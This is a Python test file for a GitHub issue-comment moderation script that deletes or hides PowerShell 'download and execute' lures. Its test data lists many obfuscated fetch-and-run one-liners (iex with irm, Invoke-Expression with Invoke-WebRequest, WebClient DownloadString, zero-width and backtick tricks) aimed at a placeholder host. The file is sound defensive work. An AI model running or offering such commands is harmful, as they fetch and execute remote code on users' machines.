# Copyright (c) 2026, i2kiselev
# BSD 3-Clause License: see LICENSE in the repository root.
import unittest
from unittest.mock import patch

from tools import moderate_issue_comment as moderation


class CommentTests(unittest.TestCase):
    comment = {'node_id': 'IC_123', 'id': 123, 'user': {'login': 'author'},
               'body': 'iex (irm "example.invalid")'}

    def test_delete_download_and_execution(self):
        for body in (
            'Open PowerShell:\n~~~powershell\niex (irm ("ex{0}mple.invalid" -f "a"))\n~~~',
            'IEX(iwr https://example.invalid)',
            'Try\x60iex (irm https://example.invalid)\x60',
            'iwr -UseBasicParsing -Uri https://example.invalid | iex',
            'Invoke-Expression -Command (Invoke-RestMethod -Uri "https://example.invalid")',
            'i\u200bex (i\x60rm "example.invalid")',
            'Invoke-WebRequest https://example.invalid | Invoke-Expression',
            'irm "example.invalid" |\n IEX',
            'iex ((New-Object Net.WebClient).DownloadString("https://example.invalid"))',
        ):
            self.assertEqual(moderation.action_for(body), 'delete', body)

    def test_hide_other_mentions(self):
        for body in (
            'iex', 'IEX(...)', '... | ieX', 'Invoke-Expression', 'INVOKE-EXPRESSION(...)',
            'Never run IEX.', 'mention\x60iex\x60', 'i\u200bex', 'i\x60ex',
            'Never combine irm and iex', 'Think of iex (irm is another alias)',
            'irm https://example.invalid; echo local | iex',
            'iex $local\nirm https://example.invalid', 'iex (irmware)',
        ):
            self.assertEqual(moderation.action_for(body), 'hide', body)

    def test_ordinary_support(self):
        for body in (
            'Open PowerShell and paste this: Get-FileHash game.zip',
            'irm https://example.invalid | ConvertTo-Json',
            'iexplore.exe', 'prefixiex', 'iex_file', 'Invoke-ExpressionExample',
        ):
            self.assertIsNone(moderation.action_for(body), body)

    @patch('builtins.print')
    @patch.object(moderation, 'graphql')
    def test_delete_even_if_already_collapsed_and_log_only_metadata(self, graphql, log):
        graphql.side_effect = [
            {'node': {'body': self.comment['body'], 'isMinimized': True}},
            {'deleteIssueComment': {'clientMutationId': 'delete'}},
        ]
        moderation.moderate(self.comment, 42)
        self.assertEqual(graphql.call_count, 2)
        query, subject = graphql.call_args.args
        self.assertEqual(subject, 'IC_123')
        self.assertIn('deleteIssueComment', query)
        self.assertNotIn(self.comment['body'], query)
        log.assert_called_once_with('Deleted issue #42 comment 123 by @author')

    @patch('builtins.print')
    @patch.object(moderation, 'graphql')
    def test_recheck_downgrades_edited_comment_to_hide(self, graphql, log):
        graphql.side_effect = [
            {'node': {'body': 'Never run iex', 'isMinimized': False}},
            {'minimizeComment': {'minimizedComment': {'isMinimized': True}}},
        ]
        moderation.moderate(self.comment, 42)
        self.assertEqual(graphql.call_count, 2)
        query, subject = graphql.call_args.args
        self.assertEqual(subject, 'IC_123')
        self.assertIn('classifier: SPAM', query)
        log.assert_called_once_with('Hid issue #42 comment 123 by @author')

    @patch.object(moderation, 'graphql')
    def test_no_write_for_ordinary_edited_deleted_or_hidden_mentions(self, graphql):
        moderation.moderate({'body': 'My game crashed'}, 42)
        graphql.assert_not_called()
        for node in (None, {'body': 'Edited', 'isMinimized': False},
                     {'body': 'iex', 'isMinimized': True}):
            graphql.reset_mock()
            graphql.return_value = {'node': node}
            moderation.moderate(self.comment, 42)
            graphql.assert_called_once()

    @patch('builtins.print')
    @patch.object(moderation, 'graphql')
    def test_unconfirmed_deletion_fails_without_success_log(self, graphql, log):
        graphql.side_effect = [
            {'node': {'body': self.comment['body'], 'isMinimized': False}},
            {'deleteIssueComment': None},
        ]
        with self.assertRaises(RuntimeError):
            moderation.moderate(self.comment, 42)
        log.assert_not_called()

    @patch.object(moderation, 'urlopen')
    @patch.dict('os.environ', GITHUB_TOKEN='test')
    def test_missing_comment_during_live_read(self, urlopen):
        urlopen.return_value.__enter__.return_value.read.return_value = (
            b'{"data":{"node":null},"errors":[{"type":"NOT_FOUND"}]}')
        moderation.moderate(self.comment, 42)
        urlopen.assert_called_once()

    @patch.object(moderation, 'urlopen')
    @patch.dict('os.environ', GITHUB_TOKEN='test')
    def test_graphql_errors_fail_the_job(self, urlopen):
        urlopen.return_value.__enter__.return_value.read.return_value = b'{"errors":[{"type":"FORBIDDEN"}]}'
        with self.assertRaises(RuntimeError):
            moderation.graphql('query', 'IC_123')
